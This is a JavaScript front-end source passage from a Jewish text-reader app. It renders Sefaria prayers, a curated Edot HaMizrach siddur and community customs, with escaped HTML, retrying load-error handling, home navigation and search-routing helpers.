        function getPrayerFallbackParagraphs(rawText) {
            // Returns raw (unescaped) paragraphs -- callers escape at the point
            // text becomes HTML (see displayPrayer's heHtml/enHtml construction
            // and renderHebrewParagraph/renderEnglishParagraph).
            const normalized = normalizeDisplayText(String(rawText || '')).replaceAll('\r', '').trim();
            if (!normalized) return [];
            return normalized
                .split(/\n{2,}/)
                .map(p => p.trim())
                .filter(Boolean);
        }

        async function displayPrayer(prayerName, options = {}) {
            // Shares readText's counter: whichever reader load started last
            // is the one that paints.
            const myRequestId = ++_readTextRequestGen;
            leaveViewScroll();
            appState.shownView = null;
            await swapView(() => {
                homeGrid.style.display = 'none';
                showReaderSkeleton(getPrayerDisplayName(prayerName));
                closeMobilePanels();
                closeTextsMenu();
                closeReaderSettingsPanel();
                setReaderSubtitle('');
                readerTopBar?.classList.add('hidden');
            }, { transition: options.loadRetryAttempt == null });
            if (myRequestId !== _readTextRequestGen) return;

            try {
                await ensurePrayerListLoaded();
                let prayerData = textsCache.prayers[prayerName];
                if (!prayerData) {
                    prayerData = await fetchPrayerData(prayerName);
                    textsCache.prayers[prayerName] = prayerData;
                }

                if (myRequestId !== _readTextRequestGen) return;
                paintPrayerView(prayerData, prayerName, options);
            } catch (err) {
                if (myRequestId !== _readTextRequestGen) return;
                hideReaderSkeleton({ loaded: false });
                applySidebarVisibility();
                renderPrayerLoadError(prayerName, options, err);
            }
        }

        // Both 404, and the preview says the name maps to no prayer at all:
        // retrying won't make one (audit L-3). Sefaria failing to answer is a
        // 404 there too, so anything else may still load on a retry.
        async function prayerNotFoundError(staticResp, sefariaResp) {
            const detail = staticResp.status === 404 && sefariaResp.status === 404
                ? await staticResp.json().then((body) => String(body?.error || ''), () => '')
                : '';
            return Object.assign(new Error('Prayer not found'), { retryable: !/not found/i.test(detail) });
        }

        // Fetch prayer preview and Sefaria full text in parallel.
        async function fetchPrayerData(prayerName) {
            const [staticResp, sefariaResp] = await Promise.all([
                regionFetch(`/api/prayer/${encodeURIComponent(prayerName)}?lang=${encodeURIComponent(getCurrentLanguage())}`),
                regionFetch(`/api/siddur/full/${encodeURIComponent(prayerName)}?lang=${encodeURIComponent(getCurrentLanguage())}`)
            ]);
            let prayerData;
            if (staticResp.ok) {
                prayerData = await staticResp.json();
            } else {
                // No static preview entry for this title — only truly fatal if
                // Sefaria's full liturgical text is unavailable too. Otherwise
                // build a minimal prayerData from Sefaria's response alone
                // instead of discarding a successful fetch just because the
                // separate preview endpoint 404d (a "prayer books not loading
                // at all" case for titles with no hand-curated preview).
                if (!sefariaResp.ok) throw await prayerNotFoundError(staticResp, sefariaResp);
                prayerData = { title: prayerName, content: { he: '', en: '' } };
            }
            // Augment he/en with full Sefaria liturgical text if available
            if (sefariaResp.ok) augmentPrayerWithSefaria(prayerData, prayerName, await sefariaResp.json());
            return prayerData;
        }

        // heHtml/enHtml are trusted pre-built HTML strings (rendered
        // directly via the isHtml path), so their content is escaped
        // here at the point each tag is built. paragraphPairs instead
        // stores raw (unescaped) text -- its consumer,
        // renderPrayerBilingualRow/renderHebrewParagraph/
        // renderEnglishParagraph, is the single point where that text
        // becomes HTML and escapes it there. Keeping both variants
        // raw-vs-escaped straight here (rather than escaping once and
        // reusing the same string for both) is what avoids
        // double-escaping paragraphPairs downstream.
        //
        // he/en are normalized with normalizeDisplayTextPreservingEmphasis()
        // rather than normalizeDisplayText() so Sefaria's <b>/<strong>/
        // <i>/<em> rubric emphasis survives into paragraphPairs (and
        // heHtml/enHtml, escaped below via
        // escapeDisplayTextPreservingEmphasis()) instead of being
        // stripped like every other tag. isDuplicateLeadingLine()'s own
        // normalizeComparablePrayerTitle() call re-normalizes with the
        // full strip internally, so passing it emphasis-preserving text
        // doesn't change that comparison.
        function augmentPrayerWithSefaria(prayerData, prayerName, sefariaData) {
            if (!sefariaData.lines || sefariaData.lines.length === 0) return;
            const fallbackHeParagraphs = getPrayerFallbackParagraphs(prayerData?.content?.he || '');
            const fallbackEnParagraphs = getPrayerFallbackParagraphs(prayerData?.content?.en || '');
            const paragraphPairs = [];
            const isDuplicateLeadingLine = leadingTitleSkipper(prayerData?.title || prayerName, paragraphPairs);
            let heHtml = '';
            let enHtml = '';

            sefariaData.lines.forEach(line => {
                const entry = line.type === 'header'
                    ? prayerHeaderEntry(line, isDuplicateLeadingLine)
                    : prayerParagraphEntry(line, isDuplicateLeadingLine, fallbackHeParagraphs, fallbackEnParagraphs);
                if (!entry) return;
                heHtml += entry.heHtml;
                enHtml += entry.enHtml;
                paragraphPairs.push(entry.pair);
            });

            prayerData.content.he = heHtml;
            prayerData.content.en = enHtml;
            prayerData.paragraphPairs = paragraphPairs;
            prayerData.hasSefaria = true;
        }

        // A predicate that is true once, for the first line that only repeats the prayer's title.
        function leadingTitleSkipper(title, paragraphPairs) {
            const comparablePrayerTitle = normalizeComparablePrayerTitle(title);
            let skippedLeadingDuplicateTitle = false;
            return (heCandidate = '', enCandidate = '') => {
                if (skippedLeadingDuplicateTitle || paragraphPairs.length > 0 || !comparablePrayerTitle) {
                    return false;
                }
                const comparableLine = normalizeComparablePrayerTitle(`${heCandidate} ${enCandidate}`);
                if (!comparableLine) return false;
                const duplicate = comparableLine === comparablePrayerTitle
                    || comparableLine.startsWith(`${comparablePrayerTitle} `)
                    || comparablePrayerTitle.startsWith(`${comparableLine} `);
                if (duplicate) {
                    skippedLeadingDuplicateTitle = true;
                }
                return duplicate;
            };
        }

        function prayerHeaderEntry(line, isDuplicateLeadingLine) {
            const heHeaderRaw = normalizeDisplayTextPreservingEmphasis(line.he || '');
            const enHeaderRaw = normalizeDisplayTextPreservingEmphasis(line.en || '');
            if (isDuplicateLeadingLine(heHeaderRaw, enHeaderRaw)) return null;
            return {
                heHtml: `<h3 class="text-xl font-bold font-hebrew mt-8 mb-3 pb-1 border-b border-slate-200" lang="he">${escapeDisplayTextPreservingEmphasis(heHeaderRaw)}</h3>`,
                enHtml: `<h3 class="text-xl font-bold font-serif mt-8 mb-3 pb-1 border-b border-slate-200">${escapeDisplayTextPreservingEmphasis(enHeaderRaw)}</h3>`,
                pair: { type: 'header', he: heHeaderRaw, en: enHeaderRaw },
            };
        }

        // Paragraph lines borrow the preview's text where Sefaria has none.
        function prayerParagraphEntry(line, isDuplicateLeadingLine, fallbackHeParagraphs, fallbackEnParagraphs) {
            const heLine = normalizeDisplayTextPreservingEmphasis(line.he || '');
            const enLine = normalizeDisplayTextPreservingEmphasis(line.en || '');
            if (isDuplicateLeadingLine(heLine, enLine)) return null;
            let heParagraph = heLine;
            let enParagraph = enLine;

            if (!heParagraph && fallbackHeParagraphs.length > 0) {
                heParagraph = fallbackHeParagraphs.shift();
            }
            if (!enParagraph && fallbackEnParagraphs.length > 0) {
                enParagraph = fallbackEnParagraphs.shift();
            }

            if (!heParagraph && !enParagraph) return null;

            return {
                heHtml: heParagraph ? `<p class="mb-3">${escapeDisplayTextPreservingEmphasis(heParagraph)}</p>` : '',
                enHtml: enParagraph ? `<p class="mb-3">${escapeDisplayTextPreservingEmphasis(enParagraph)}</p>` : '',
                pair: { type: 'paragraph', he: heParagraph, en: enParagraph },
            };
        }

        function paintPrayerView(prayerData, prayerName, options) {
            hideReaderSkeleton();
            applySidebarVisibility();

            document.getElementById('readerTitle').innerText = getPrayerDisplayName(prayerData.title || prayerName);
            setCurrentView('prayer', prayerName, getPrayerDisplayName(prayerData.title || prayerName), options);

            // Store current prayer content globally for language switching
            window.currentPrayerContent = prayerData.content;
            window.currentPrayerParagraphPairs = prayerData.paragraphPairs || [];
            window.currentPrayerIsHtml = prayerData.hasSefaria || false;
            window.currentPrayerName = prayerName;
            window.currentCommunityData = null;
            window.currentTextPayload = null;
            window.currentTextPayloadChain = [];
            resetInfiniteReaderState(null);
            collapseCommentaryPanel();
            resetSelectionInsights();
            syncReaderSettingsVisibility();

            document.getElementById('readerContent').innerHTML = renderPrayerContent(prayerData.content, prayerName);
            document.getElementById('readerSources').innerHTML = '';
            applyReaderPreferences();

            sidebarContent.innerHTML = `
                <div class="text-xs space-y-2">
                    <div><span class="font-bold text-slate-700">${t('shell.from')}</span> <span class="text-slate-500">${prayerData.hasSefaria ? t('shell.sefaria_liturgy_collection') : t('shell.sefaria_prayer_book_preview')}</span></div>
                    <div><span class="font-bold text-slate-700">${t('shell.languages')}</span> <span class="text-slate-500">${t('shell.hebrew_amp_english')}</span></div>
                </div>`;

            if (!restoreViewScroll(options.restoreScroll, 'prayer')) scrollPrimaryToTop('smooth');
        }

        // L-3: the prayer's own name stays the title (not the last view's),
        // with an alert: Retry when the network or Sefaria failed, "Back to
        // prayers" when there is no such prayer.
        function renderPrayerLoadError(prayerName, options, err) {
            const content = document.getElementById('readerContent');
            const regions = window.ShelahLoadRegion;
            if (!content || !regions) return;
            document.getElementById('readerTitle').textContent = getPrayerDisplayName(prayerName);
            readerTopBar?.classList.add('hidden');
            const missing = err?.retryable === false;
            const attempt = Number(options.loadRetryAttempt) || 0;
            const retry = (nextAttempt) => {
                if (reader.classList.contains('hidden')) return;
                void displayPrayer(prayerName, { ...options, loadRetryAttempt: nextAttempt });
            };
            regions.renderRegionError(content, {
                message: missing
                    ? t('shell.this_prayer_isnt_in_the_library')
                    : t('shell.couldnt_load_this_prayer_check_your'),
                retry: missing ? null : () => retry(0),
                actions: missing ? [{ label: t('shell.back_to_prayers'), onClick: () => openTextsMenu() }] : [],
            });
            if (missing) {
                if (options.fromRoute) window.ShelahRouter?.markNotFound();
            } else {
                regions.retryLater(content, retry, { attempt });
            }
        }

        function renderPrayerContent(_content, prayerName = '') {
            let html = renderPrayerNavigation(prayerName);
            html += '<div class="prose prose-slate max-w-none font-serif leading-relaxed text-slate-800">';
            html += `<div id="prayer-display" class="prayer-clean-lines"></div>`;
            html += `</div>`;

            return html;
        }

        // ─── Siddur (Prayers redesign) ─────────────────────────────────────
        // The curated Edot HaMizrach siddur at /siddur/<rite>[/<service>[/<section>]].
        // static/js/siddur.js (window.ShelahSiddur) loads and draws the page
        // body; this owns the reader chrome, the split displayPrayer has.
        // prepare() only loads, so a load this view has moved on from is
        // dropped before anything is drawn.
        async function displaySiddur(value, options = {}) {
            const myRequestId = ++_readTextRequestGen;
            leaveViewScroll();
            appState.shownView = null;
            await swapView(() => {
                homeGrid.style.display = 'none';
                showReaderSkeleton(t('shell.siddur'));
                closeMobilePanels();
                closeTextsMenu();
                closeReaderSettingsPanel();
                setReaderSubtitle('');
                readerTopBar?.classList.add('hidden');
            }, { transition: options.loadRetryAttempt == null });
            if (myRequestId !== _readTextRequestGen) return;

            const siddur = window.ShelahSiddur;
            try {
                if (!siddur) throw new Error('The siddur module has not loaded');
                const prepared = await siddur.prepare(value);
                if (myRequestId !== _readTextRequestGen) return;
                hideReaderSkeleton();
                applySidebarVisibility();

                window.currentPrayerContent = null;
                window.currentPrayerParagraphPairs = [];
                window.currentPrayerIsHtml = false;
                window.currentPrayerName = null;
                window.currentCommunityData = null;
                window.currentTextPayload = null;
                window.currentTextPayloadChain = [];
                resetInfiniteReaderState(null);
                collapseCommentaryPanel();
                resetSelectionInsights();
                syncReaderSettingsVisibility();
                document.getElementById('readerSources').innerHTML = '';

                const { label, section } = siddur.mount(document.getElementById('readerContent'), prepared);
                document.getElementById('readerTitle').innerText = label;
                const where = prepared.where;
                const riteEn = prepared.toc?.rite?.title?.en;
                const labelEn = where?.service?.title?.en
                    ? (where.section?.title?.en && where.service.sections?.length > 1
                        ? `${where.section.title.en} · ${where.service.title.en}`
                        : where.service.title.en)
                    : (riteEn ? `Siddur · ${riteEn}` : '');
                setCurrentView('siddur', value, label, { ...options, labelEn });
                const source = prepared.toc.source;
                sidebarContent.innerHTML = `
                    <div class="text-xs space-y-2">
                        <div><span class="font-bold text-slate-700">${t('shell.from')}</span> <span class="text-slate-500">${escapeHtml(source.index)} · Sefaria</span></div>
                        <div><span class="font-bold text-slate-700">${t('shell.hebrew')}</span> <span class="text-slate-500">${escapeHtml(`${source.he.title} (${source.he.license})`)}</span></div>
                        <div><span class="font-bold text-slate-700">${t('shell.english')}</span> <span class="text-slate-500">${escapeHtml(`${source.en.title} (${source.en.license})`)}</span></div>
                    </div>`;
                renderSiddurMenus();
                if (!section && !restoreViewScroll(options.restoreScroll, 'siddur')) scrollPrimaryToTop('auto');
            } catch (err) {
                if (myRequestId !== _readTextRequestGen) return;
                hideReaderSkeleton({ loaded: false });
                applySidebarVisibility();
                renderSiddurLoadError(value, options, err);
            }
        }

        // A page the siddur doesn't have gets "Back to the siddur" (and the
        // next visit a real 404); anything else -- offline, a server error --
        // offers Retry and retries on its own (static/js/load-region.js).
        function renderSiddurLoadError(value, options, err) {
            const content = document.getElementById('readerContent');
            const regions = window.ShelahLoadRegion;
            if (!content || !regions) return;
            document.getElementById('readerTitle').textContent = t('shell.siddur');
            readerTopBar?.classList.add('hidden');
            const missing = err?.name === 'SiddurNotFound';
            const attempt = Number(options.loadRetryAttempt) || 0;
            const retry = (nextAttempt) => {
                if (reader.classList.contains('hidden')) return;
                void displaySiddur(value, { ...options, loadRetryAttempt: nextAttempt });
            };
            regions.renderRegionError(content, {
                message: missing
                    ? t('shell.this_page_isnt_in_the_siddur')
                    : t('shell.couldnt_load_the_siddur_check_your'),
                retry: missing ? null : () => retry(0),
                actions: missing ? [{ label: t('shell.back_to_the_siddur'), onClick: () => void displaySiddur('edot-hamizrach') }] : [],
            });
            if (missing) {
                if (options.fromRoute) window.ShelahRouter?.markNotFound();
            } else {
                regions.retryLater(content, retry, { attempt });
            }
        }

        // The siddur's table of contents in the Texts menu and the sidebar,
        // with the service on screen marked. Called when those menus load,
        // on a language switch, and by main.js once the module is up (it can
        // arrive after the classic script first asks). A function
        // declaration, so the startup toggleLanguage can call it early.
        function renderSiddurMenus() {
            const siddur = window.ShelahSiddur;
            if (!siddur) return;
            const shown = appState?.currentView?.type === 'siddur' ? String(appState.currentView.value || '') : '';
            const current = shown.split('/')[1] || null;
            const mounts = [
                [document.getElementById('siddurTocMenu'), { compact: false, current }],
                [document.getElementById('siddurTocSidebar'), { compact: true, current }],
            ];
            mounts.forEach(([mount, opts]) => { void renderSiddurMount(mount, opts, 0); });
        }
        window.renderSiddurMenus = renderSiddurMenus;

        // One menu's table of contents. A failed load retries on the region's
        // own backoff (attempt carries through, so the delays grow and then
        // stop for a manual Retry) instead of starting over at the shortest
        // delay every time -- which retried a dead endpoint forever.
        function renderSiddurMount(mount, opts, attempt) {
            const siddur = window.ShelahSiddur;
            if (!mount || !siddur) return Promise.resolve();
            return siddur.renderToc(mount, opts).catch(() => {
                failListRegions([mount],
                    t('shell.couldnt_load_the_siddur_check_your'),
                    (next) => renderSiddurMount(mount, opts, next), attempt);
            });
        }

        // Siddur links (menus, cards, breadcrumb, next/previous) are real
        // links -- a new tab, a copied or shared URL all work -- that a plain
        // click opens in place.
        document.addEventListener('click', (event) => {
            const link = /** @type {Element} */ (event.target).closest?.('a[data-siddur-path]');
            if (!link || event.defaultPrevented || event.button !== 0
                || event.metaKey || event.ctrlKey || event.shiftKey || event.altKey) return;
            event.preventDefault();
            void displaySiddur(link.dataset.siddurPath);
        });

        async function displayCommunity(communityName, options = {}) {
            const myRequestId = ++_readTextRequestGen;
            leaveViewScroll();
            appState.shownView = null;
            await swapView(() => {
                homeGrid.style.display = 'none';
                showReaderSkeleton(getCommunityDisplayName(communityName));
                closeMobilePanels();
                closeTextsMenu();
                closeReaderSettingsPanel();
                setReaderSubtitle('');
                readerTopBar?.classList.add('hidden');
            }, { transition: options.loadRetryAttempt == null });
            if (myRequestId !== _readTextRequestGen) return;

            try {
                let communityData = textsCache.communities[communityName];
                if (!communityData) {
                    communityData = await fetchCommunityData(communityName);
                    textsCache.communities[communityName] = communityData;
                }

                if (myRequestId !== _readTextRequestGen) return;
                paintCommunityView(communityData, communityName, options);
            } catch (err) {
                if (myRequestId !== _readTextRequestGen) return;
                hideReaderSkeleton({ loaded: false });
                applySidebarVisibility();
                renderCommunityLoadError(communityName, options, err);
            }
        }

        async function fetchCommunityData(communityName) {
            const response = await regionFetch(`/api/community/${encodeURIComponent(communityName)}`);
            // The customs are the app's own data: a 404 is a name it
            // doesn't have, and a retry won't change that.
            if (!response.ok) {
                throw Object.assign(new Error(`Community request failed (${response.status})`), { retryable: response.status !== 404 });
            }
            return response.json();
        }

        function communitySidebarMarkup(communityData, communityLabel) {
            const majorSources = Array.isArray(communityData?.major_authorities)
                ? communityData.major_authorities.slice(0, 4).join(', ')
                : '';
            return `
                <div class="text-xs space-y-2">
                    <div><span class="font-bold text-slate-700">${t('shell.community')}</span> <span class="text-slate-500">${communityLabel}</span></div>
                    <div><span class="font-bold text-slate-700">${t('shell.source_base')}</span> <span class="text-slate-500">${t('shell.community_source_registry_major_poskim')}</span></div>
                    ${majorSources ? `<div><span class="font-bold text-slate-700">${t('shell.major_authorities')}</span> <span class="text-slate-500" dir="auto">${escapeHtml(communitySourceText(majorSources))}</span></div>` : ''}
                    <div><span class="font-bold text-slate-700">${t('shell.primary_origin')}</span> <span class="text-slate-500" dir="auto">${communityData.primary_origin ? escapeHtml(communityLabelText(communityData.primary_origin)) : '--'}</span></div>
                </div>`;
        }

        function paintCommunityView(communityData, communityName, options) {
            hideReaderSkeleton();
            applySidebarVisibility();

            // A link can spell the name loosely (/?community=moroccan);
            // the data's own name is the one to show.
            const canonicalName = String(communityData?.name || communityName).trim();
            const communityLabel = getCommunityDisplayName(canonicalName);
            const communityTitle = t('shell.community_customs_title', { name: communityLabel });
            document.getElementById('readerTitle').innerText = communityTitle;
            setCurrentView('community', communityName, communityTitle, options);
            document.getElementById('readerContent').innerHTML = renderCommunityContent(communityData);
            window.currentCommunityData = communityData;
            window.currentPrayerContent = null;
            window.currentPrayerParagraphPairs = [];
            window.currentPrayerName = null;
            window.currentTextPayload = null;
            window.currentTextPayloadChain = [];
            resetInfiniteReaderState(null);
            collapseCommentaryPanel();
            resetSelectionInsights();
            syncReaderSettingsVisibility();
            document.getElementById('readerSources').innerHTML = '';

            sidebarContent.innerHTML = communitySidebarMarkup(communityData, communityLabel);

            if (!restoreViewScroll(options.restoreScroll, 'community')) scrollPrimaryToTop('smooth');
        }

        function renderCommunityLoadError(communityName, options, err) {
            const content = document.getElementById('readerContent');
            const regions = window.ShelahLoadRegion;
            if (!content || !regions) return;
            const missing = err?.retryable === false;
            const attempt = Number(options.loadRetryAttempt) || 0;
            const retry = (nextAttempt) => {
                if (reader.classList.contains('hidden')) return;
                void displayCommunity(communityName, { ...options, loadRetryAttempt: nextAttempt });
            };
            regions.renderRegionError(content, {
                message: missing
                    ? t('shell.there_are_no_customs_for_this')
                    : t('shell.couldnt_load_these_customs_check_your'),
                retry: missing ? null : () => retry(0),
                actions: missing ? [{ label: t('shell.back_to_communities'), onClick: () => openTextsMenu() }] : [],
            });
            if (missing) {
                if (options.fromRoute) window.ShelahRouter?.markNotFound();
            } else {
                regions.retryLater(content, retry, { attempt });
            }
        }

        // The customs data is English; its titles and sources have Hebrew
        // names (static/js/community-labels.js). Unknown text stays as is.
        function communityLabelText(text) {
            const labels = window.ShelahCommunityLabels;
            const lang = isHebrewMode() ? 'he' : 'en';
            return labels ? labels.label(String(text || '').trim(), lang) : String(text || '').trim();
        }

        function communitySourceText(text) {
            const labels = window.ShelahCommunityLabels;
            const lang = isHebrewMode() ? 'he' : 'en';
            return labels ? labels.sourceList(text, lang) : String(text || '').trim();
        }

        // A "weigh this" chip for entries the research marked disputed, regional
        // or thinly sourced. Words, not colour alone; well-attested shows none.
        function communityConfidenceChip(confidence) {
            const info = window.ShelahCommunityLabels?.confidence(confidence, getCurrentLanguage());
            if (!info) return '';
            return `<span class="community-confidence" data-confidence="${escapeHtml(info.key)}" title="${escapeHtml(info.hint)}">${escapeHtml(info.label)}</span>`;
        }

        // The line under a disputed, regional or thinly sourced entry: rabbis rule
        // differently, so the reader asks their own. Nothing for well-attested.
        function communityRabbiNote(confidence) {
            const info = window.ShelahCommunityLabels?.confidence(confidence, getCurrentLanguage());
            if (!info) return '';
            return `<p class="community-rabbi-note" data-confidence="${escapeHtml(info.key)}" dir="auto">${escapeHtml(info.note)}</p>`;
        }

        // The hand-written Hebrew of a field ("topic_he") in Hebrew mode; the English otherwise or when there is none.
        function communityText(item, field) {
            const english = String(item?.[field] ?? '').trim();
            if (!isHebrewMode()) return english;
            return String(item?.[`${field}_he`] ?? '').trim() || english;
        }

        // Subgroup differences: "Turkish: no rice." One line each.
        function communityVariantsHtml(variants) {
            const rows = (Array.isArray(variants) ? variants : [])
                .filter((v) => v && typeof v === 'object' && String(v.practice || '').trim())
                .map((v) => {
                    const subgroup = String(v.subgroup || '').trim();
                    const label = subgroup ? `<span class="font-semibold">${escapeHtml(subgroup)}:</span> ` : '';
                    return `<li>${label}${escapeHtml(String(v.practice).trim())}</li>`;
                });
            if (!rows.length) return '';
            return `<div class="community-variants">
                <p class="community-subhead">${t('shell.where_communities_differ')}</p>
                <ul class="list-disc ml-5 text-slate-600 text-sm space-y-1" dir="auto">${rows.join('')}</ul>
            </div>`;
        }

        function communityExternalLink(url, text) {
            const href = safeHref(url);
            if (href === '#') return escapeHtml(text);
            return `<a class="community-link" href="${href}" target="_blank" rel="noopener noreferrer">${escapeHtml(text)}<span class="sr-only"> ${t('shell.opens_in_a_new_tab')}</span></a>`;
        }

        // "Source: X" (linked when the entry names the page it came from), then
        // up to three further references that are not the same page.
        function communitySourceHtml(item) {
            const source = communitySourceText(item.source);
            const sourceUrl = String(item.source_url || '').trim();
            const refs = (Array.isArray(item.references) ? item.references : [])
                .filter((r) => r?.url && r.title && String(r.url).trim() !== sourceUrl)
                .slice(0, 3);
            if (!source && !refs.length) return '';
            const parts = [];
            if (source) {
                parts.push(`<span class="font-semibold">${t('shell.source')}</span> ${sourceUrl ? communityExternalLink(sourceUrl, source) : escapeHtml(source)}`);
            }
            if (refs.length) {
                parts.push(`<span class="font-semibold">${t('shell.also')}</span> ${refs.map((r) => communityExternalLink(r.url, r.title)).join(' · ')}`);
            }
            return `<p class="text-slate-500 text-xs mt-1" dir="auto">${parts.join(' &nbsp;|&nbsp; ')}</p>`;
        }

        // "Disputes" and "gaps" from the research: what sources disagree on, and
        // what this page does not (yet) document. Collapsed; native <details>.
        function communityNotesHtml(communityData) {
            const block = (title, items, intro = '') => {
                if (!items.length) return '';
                const note = intro ? `<p class="community-rabbi-note" dir="auto">${escapeHtml(intro)}</p>` : '';
                const listItems = items.map((x) => `<li>${escapeHtml(x)}</li>`).join('');
                return `<details class="community-notes">
                        <summary>${escapeHtml(title)} <span class="community-notes-count">(${items.length})</span></summary>
                        ${note}
                        <ul class="list-disc ml-5 text-slate-600 text-sm space-y-1" dir="auto">${listItems}</ul>
                   </details>`;
            };
            const list = (value) => (Array.isArray(value) ? value : []).map((x) => String(x || '').trim()).filter(Boolean);
            const html = block(t('shell.where_sources_disagree'), list(communityData?.disputes),
                    t('shell.rabbis_differ_on_these_points_each'))
                + block(t('shell.not_yet_documented'), list(communityData?.gaps));
            return html ? `<div class="prayer-clean-row py-2"><div class="prayer-clean-en" dir="ltr">${html}</div></div>` : '';
        }

        function communityDistinctiveHtml(communityData) {
            const items = (Array.isArray(communityData?.distinctive_customs) ? communityData.distinctive_customs : [])
                .filter((c) => c?.name);
            if (!items.length) return '';
            const rows = items.map((c) => `
                <div class="prayer-clean-row border-b border-slate-200 last:border-b-0 py-2">
                    <div class="prayer-clean-en" dir="ltr">
                        <div class="font-semibold text-slate-800" dir="auto">${escapeHtml(communityText(c, 'name'))}${communityConfidenceChip(c.confidence)}</div>
                        ${communityText(c, 'description') ? `<p class="text-slate-700 mt-1" dir="auto">${escapeHtml(communityText(c, 'description'))}</p>` : ''}
                        ${communityRabbiNote(c.confidence)}
                        ${c.when ? `<p class="text-slate-500 text-xs mt-1" dir="auto"><span class="font-semibold">${t('shell.when')}</span> ${escapeHtml(c.when)}</p>` : ''}
                        ${communitySourceHtml(c)}
                    </div>
                </div>`).join('');
            return `
                <div class="prayer-clean-row border-b border-slate-200 py-2">
                    <div class="prayer-clean-en" dir="ltr"><h3 class="font-bold text-slate-800" dir="auto">${t('shell.distinctive_customs')}</h3></div>
                </div>${rows}`;
        }

        function renderCommunityContent(communityData) {
            const communityName = String(communityData?.name || '').trim();
            const communityLabel = getCommunityDisplayName(communityName);
            const customs = communityData?.customs || {};

            const entries = Object.values(customs)
                .filter((item) => item && typeof item === 'object')
                .sort((a, b) => {
                    const aCategory = String(a.category || '').toLowerCase();
                    const bCategory = String(b.category || '').toLowerCase();
                    if (aCategory !== bCategory) return aCategory.localeCompare(bCategory);
                    return String(a.topic || '').toLowerCase().localeCompare(String(b.topic || '').toLowerCase());
                });

            let rows = '';
            rows += `
                <div class="prayer-clean-row border-b border-slate-200 last:border-b-0 py-2">
                    <div class="prayer-clean-en" dir="ltr">
                        <div class="font-bold text-slate-800" dir="auto">${escapeHtml(t('shell.community_customs_title', { name: isHebrewMode() ? communityLabel : communityName }))}</div>
                        ${communityData?.primary_origin
                    ? `<div class="text-slate-600 mt-1" dir="auto"><span class="font-semibold">${t('shell.primary_origin')}</span> ${escapeHtml(communityLabelText(communityData.primary_origin))}</div>`
                    : ''}
                    </div>
                </div>
            `;

            if (!entries.length) {
                rows += `
                    <div class="prayer-clean-row border-b border-slate-200 last:border-b-0 py-2">
                        <div class="prayer-clean-en text-slate-500 italic" dir="ltr">
                            ${t('shell.no_structured_customs_are_available_for')}
                        </div>
                    </div>
                `;
            } else {
                entries.forEach((item) => {
                    const category = String(item.category || '').trim();
                    const topic = String(item.topic || '').trim();
                    const topicHe = isHebrewMode() ? String(item.topic_he || '').trim() : '';
                    const title = [category && communityLabelText(category), topicHe || (topic && communityLabelText(topic))]
                        .filter(Boolean).join(': ') || t('shell.custom_entry');
                    const ruling = communityText(item, 'ruling');
                    const practices = Array.isArray(item.common_practices)
                        ? item.common_practices.map((entry) => String(entry || '').trim()).filter(Boolean)
                        : [];
                    const practiceItems = practices.map((entry) => `<li>${escapeHtml(entry)}</li>`).join('');

                    rows += `
                        <div class="prayer-clean-row border-b border-slate-200 last:border-b-0 py-2">
                            <div class="prayer-clean-en" dir="ltr">
                                <div class="font-semibold text-slate-800" dir="auto">${escapeHtml(title)}${communityConfidenceChip(item.confidence)}</div>
                                ${ruling ? `<p class="text-slate-700 mt-1" dir="auto">${escapeHtml(ruling)}</p>` : ''}
                                ${communityRabbiNote(item.confidence)}
                                ${communitySourceHtml(item)}
                                ${practices.length
                            ? `<ul class="list-disc ml-5 text-slate-600 text-sm space-y-1 mt-2" dir="auto">${practiceItems}</ul>`
                            : ''}
                                ${communityVariantsHtml(item.variants)}
                            </div>
                        </div>
                    `;
                });
            }

            rows += communityDistinctiveHtml(communityData);
            rows += communityNotesHtml(communityData);

            return `<div class="prayer-clean-lines">${rows}</div>`;
        }

        function goHome(options = {}) {
            delete document.documentElement.dataset.coldView;
            // No overlay covers a reader load any more, so Home can be
            // clicked mid-load: that load must not paint (or retry) over home.
            cancelReaderLoad();
            leaveViewScroll();
            window.ShelahSiddur?.close();
            appState.currentView = null;
            appState.shownView = { type: 'home', value: null, view: null };
            window.ShelahState?.setState({ currentView: null });
            // The Daily tab also goes home (to its section): leave it lit.
            if (activeTab() !== 'daily') setActiveMobileTab('home');
            syncDocumentTitle();
            const swapped = swapView(() => {
                closeMobilePanels();
                setMobileSearchExpanded(false);
                closeReaderSettingsPanel();
                reader.classList.add('hidden');
                homeGrid.style.display = 'block';
                searchInput.value = '';
                readerTopBar?.classList.add('hidden'); // Explicitly hide readerTopBar
                hideSearchSuggestions();
                closeAskHistoryPage();
                window.currentTextPayload = null;
                window.currentTextPayloadChain = [];
                resetInfiniteReaderState(null);
                window.currentPrayerName = null;
                collapseCommentaryPanel();
                resetSelectionInsights();
                applySidebarVisibility();
                syncReaderSettingsVisibility();
                updateBookmarkButton();
                scrollPrimaryToTop('instant');
                window.scrollTo({ top: 0, behavior: 'instant' });
                if (mainContainer) {
                    mainContainer.scrollTop = 0;
                }
                window.requestAnimationFrame(() => {
                    window.scrollTo({ top: 0, behavior: 'instant' });
                });
                sidebarContent.innerHTML = `<p class="italic text-slate-400">${t('shell.search_a_halacha_to_view_cross')}</p>`;
                releaseViewScroll();
            });
            if (!options.fromRoute) {
                // A history entry of its own (Back returns to the page left),
                // written once. Going home underneath an open conversation
                // leaves it open (it is an overlay, like the calendar's date);
                // already home, the URL is unchanged and nothing is pushed.
                window.ShelahRouter?.clearRoute({
                    replace: false,
                    keep: ['conversation', 'cv', 'minhag', 'mode'],
                    patch: readerDisplayRoutePatch(),
                });
            }
            // Resolves once home is on screen (a frame later under a view
            // transition).
            return swapped;
        }

        function setQuery(q) {
            searchInput.value = q;
            searchForm.dispatchEvent(new Event('submit'));
        }

        function normalizeSearchKey(text) {
            return (text || '').toLowerCase().replace(/[^a-z0-9\s]/g, ' ').replace(/\s+/g, ' ').trim();
        }

        function shouldPreferAiSearch(query) {
            const q = (query || '').toLowerCase().trim();
            if (!q) return false;
            if (q.includes('?')) return true;
            if (/^(who|what|when|where|why|how|can|should|is|are|do|does|did|which)\b/.test(q)) return true;

            const aiKeywords = [
                'halacha', 'halakh', 'custom', 'minhag', 'kashrut', 'ruling',
                'permitted', 'forbidden', 'psak', 'practice', 'community'
            ];
            return aiKeywords.some(k => q.includes(k));
        }

        function buildTalmudRefCandidates(query) {
            const raw = String(query || '').trim();
            if (!raw) return [];

            const match = /^([a-z'"-]+(?: +[a-z'"-]+)*)\s+(\d+)([ab])$/i.exec(raw);
            if (!match) return [];

            const tractateRaw = String(match[1] || '').trim();
            const daf = `${match[2]}${String(match[3] || '').toLowerCase()}`;
